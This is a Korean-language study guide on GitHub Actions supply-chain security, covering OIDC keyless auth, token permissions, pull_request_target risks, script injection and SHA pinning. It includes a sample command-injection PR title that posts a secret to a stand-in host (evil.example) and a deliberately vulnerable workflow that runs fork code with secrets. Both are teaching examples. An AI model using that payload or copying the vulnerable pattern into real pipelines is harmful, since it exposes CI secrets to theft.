# Domain 3: OIDC 키리스 인증 및 공급망 보안 (25%)

> **핵심 목표**: 정적 장기 자격증명(Access Key)을 완전히 제거하고, `GITHUB_TOKEN` 최소 권한 제어·Script Injection 방어·Commit SHA 핀닝·Artifact Attestation(SLSA)으로 엔터프라이즈 CI/CD 공급망을 방어합니다.

---

## 1. OIDC(OpenID Connect) 키리스 클라우드 인증 아키텍처

### 1.1 정적 시크릿 대비 OIDC의 보안 우위

| 비교 항목 | 구식 정적 시크릿 (`AWS_ACCESS_KEY_ID`) | 최신 OIDC 키리스 연동 (`id-token: write`) |
| :--- | :--- | :--- |
| **자격증명 수명** | 수동 로테이션 전까지 **영구 유효** | Job 실행 동안만 유효한 **단기 STS 토큰 (15~60분)** |
| **저장소 관리** | GitHub Secrets에 평문 등록 및 주기적 교체 부담 | 저장소에 비밀 키 저장 불필요 |
| **접근 제어 세분화** | 키 1개로 모든 브랜치/환경 접근 가능 | JWT `sub` 클레임으로 **특정 Org/Repo/Branch/Environment**만 허용 |
| **감사 추적성** | CloudTrail에 단일 IAM 사용자만 기록 | `RoleSessionName`에 실행자·Run ID·Commit 추적 가능 |

### 1.2 OIDC 토큰 발급 및 검증 흐름

1. 워크플로우에 **`permissions: id-token: write`** (및 `contents: read`)를 선언합니다.
2. Job 실행 시 러너가 GitHub OIDC Provider(`https://token.actions.githubusercontent.com`)로부터 서명된 **JWT**를 발급받습니다.
3. 액션(`aws-actions/configure-aws-credentials@<SHA>`, `azure/login@<SHA>`, `google-github-actions/auth@<SHA>`)이 JWT를 클라우드 IAM STS에 제출합니다.
4. 클라우드 IAM 신뢰 정책(Trust Policy)이 **`aud`**(`sts.amazonaws.com`)와 **`sub`** 클레임을 검증한 뒤 단기 임시 토큰을 반환합니다.

```yaml
jobs:
  deploy-prod:
    runs-on: ubuntu-latest
    environment: production
    permissions:
      id-token: write   # OIDC JWT 발급 필수 권한
      contents: read    # actions/checkout 전용 최소 권한
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - name: Configure AWS Credentials via OIDC
        uses: aws-actions/configure-aws-credentials@e3dd6a429d7300a6a4c196c265a71d2d20f41501 # v4.0.2
        with:
          role-to-assume: arn:aws:iam::123456789012:role/gha-prod-deployer
          aws-region: ap-northeast-2
```

### 1.3 클라우드 IAM `sub` 클레임 설계 패턴

- **특정 리포지토리 + `production` 환경만 허용 (가장 안전)**:
  `"token.actions.githubusercontent.com:sub": "repo:my-org/my-app:environment:production"`
- **`main` 브랜치 푸시만 허용**:
  `"token.actions.githubusercontent.com:sub": "repo:my-org/my-app:ref:refs/heads/main"`
- **와일드카드 위험성**: `repo:my-org/*`처럼 넓게 열면 같은 Org 내 테스트 리포지토리가 운영 IAM Role을 탈취할 수 있습니다.

> **🎯 실전/시험 함정**: `environment: production`이 지정된 Job에서 OIDC를 호출하면, `sub` 클레임이 `ref:refs/heads/main`이 아니라 **`environment:production`** 형식으로 바뀝니다! IAM 신뢰 정책의 `sub` 형식이 Job 설정과 어긋나면 `Not authorized to perform sts:AssumeRoleWithWebIdentity` 오류가 발생합니다.

---

## 2. `GITHUB_TOKEN` 최소 권한 모델 & `pull_request_target` 방어

### 2.1 `permissions:` 선언의 핵심 규칙

* 리포지토리/조직 기본값이 `Read and write`로 열려 있더라도, 워크플로우 또는 Job 수준에서 **`permissions:` 블록에 스코프를 하나라도 명시하면 나머지 명시하지 않은 모든 스코프는 자동으로 `none`으로 잠깁니다.**
* `permissions: {}` 또는 `permissions: read-all`을 워크플로우 최상단에 두고, 각 Job에서만 필요한 최소 권한(`contents: write`, `pull-requests: write`, `packages: write`)을 여는 것이 **최소 권한 원칙(PoLP)** 의 표준입니다.

### 2.2 `pull_request` vs `pull_request_target` (Pwn Request 취약점)

| 트리거 | 실행 컨텍스트(코드 기준) | `GITHUB_TOKEN` 권한 | 포크 PR 시 Secrets 접근 | 위험도 |
| :--- | :--- | :--- | :--- | :--- |
| **`pull_request`** | PR 병합 커밋(포크 코드) | **Read-only** | **차단 (접근 불가)** | 안전 |
| **`pull_request_target`** | **베이스 브랜치(`main`) 컨텍스트** | **Read/Write** | **허용 (치명적!)** | **매우 위험** |

```yaml
# ❌ 치명적 취약 패턴 (절대 금지!): 포크 PR의 악성 코드를 베이스 권한으로 체크아웃·실행
on: pull_request_target
steps:
  - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
    with:
      ref: ${{ github.event.pull_request.head.sha }} # 공격자 코드 체크아웃!
  - run: npm test # package.json test 스크립트로 Secrets 탈취 가능
```

> **🎯 실전/시험 함정**: 포크 PR에 코멘트를 달거나 라벨을 붙이려면 `pull_request_target`을 쓰되 **절대 포크의 `head.sha`를 체크아웃하거나 빌드 스크립트를 실행하지 말아야** 합니다. 포크 코드 테스트는 `pull_request`(Read-only)에서 수행하고, 라벨/코멘트 Job은 `workflow_run`으로 분리해야 안전합니다.

---

## 3. Script Injection 방어 & 서드파티 액션 공급망 보안

### 3.1 Script Injection 원리 및 차단

* `${{ github.event.issue.title }}`, `${{ github.event.pull_request.title }}`, `${{ github.head_ref }}` 등 외부 사용자가 제어할 수 있는 컨텍스트 표현식을 `run:` 블록에 직접 삽입하면, 셸이 실행되기 전에 문자열 치환이 일어나 임의 명령 실행(RCE)이 발생합니다.
* **예시 공격**: PR 제목을 `fix"; curl -X POST -d "$SECRET" https://evil.example; echo "` 로 작성.

```yaml
# ❌ 취약한 코드
- run: echo "PR Title is ${{ github.event.pull_request.title }}"

# ✅ 안전한 코드: env 변수로 우회 전달 후 큰따옴표("$VAR")로 인용
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "PR Title is \"$PR_TITLE\""
```

### 3.2 40자 Commit SHA 핀닝 & 조직 허용 목록

1. **가변 태그(`@v4`)의 위험**: 액션 제작자 계정이 탈취되면 기존 `v4` 태그가 악성 커밋을 가리키도록 강제 푸시(Force Push)될 수 있습니다.
2. **불변 40자 SHA 핀닝**: `uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2`처럼 정확한 커밋 해시로 고정하고, **Dependabot (`package-ecosystem: "github-actions"`)** 으로 보안 업데이트 PR을 자동 수신합니다.
3. **Enterprise / Org Action Policy**: 조직 설정에서 *Allow actions created by GitHub*, *Allow actions by verified creators*, 또는 특정 SHA/패턴 화이트리스트(`actions/*`, `aws-actions/*`)만 허용하도록 제한할 수 있습니다.

---

## 4. Artifact Attestation, SBOM 및 SLSA Build Provenance

* **`actions/attest-build-provenance`**: 빌드된 컨테이너 이미지(Digest 기반)나 바이너리에 대해 암호화 서명된 **SLSA Build Provenance(출처 증명서)** 를 GitHub Sigstore 기반으로 생성·첨부합니다.
* **Artifact Verification (`gh attestation verify`)**: 배포 단계(또는 클러스터 Admission Controller)에서 해당 아티팩트가 실제로 신뢰할 수 있는 리포지토리와 워크플로우에서 빌드되었는지 검증합니다.
* **Secret Scanning & Push Protection**: GitHub Advanced Security(GHAS)와 연동해 워크플로우 로그 마스킹(`::add-mask::`)뿐만 아니라 코드 커밋 단계에서 API 키 유출을 사전 차단합니다.


---

## 5. 실전 GitHub Actions 거버넌스: Reusable Workflows vs Composite Actions 정밀 비교

| 비교 항목 | Reusable Workflow (`workflow_call`) | Composite Action (`using: 'composite'`) |
| :--- | :--- | :--- |
| **호출 위치** | **Job 수준 (`jobs.<id>.uses`)** | **Step 수준 (`steps[].uses`)** |
| **포함 가능 요소** | **여러 개의 Job**, 자체 `runs-on`, `environment`, `secrets` | 여러 개의 `run:` / `uses:` Step (단일 Job 내부에서 실행) |
| **Secrets 직접 접근** | `secrets: inherit` 또는 명시적 전달 가능 | **`secrets` 컨텍스트 직접 접근 불가** (반드시 `inputs:`로 전달!) |
| **저장 위치** | 반드시 `.github/workflows/*.yml` | 리포지토리 루트 또는 하위 디렉토리의 `action.yml` |
| **로그 가독성** | 호출된 각 Job과 Step이 독립 노드로 깔끔히 표시 | 단일 Step 내부에 접혀 출력 |
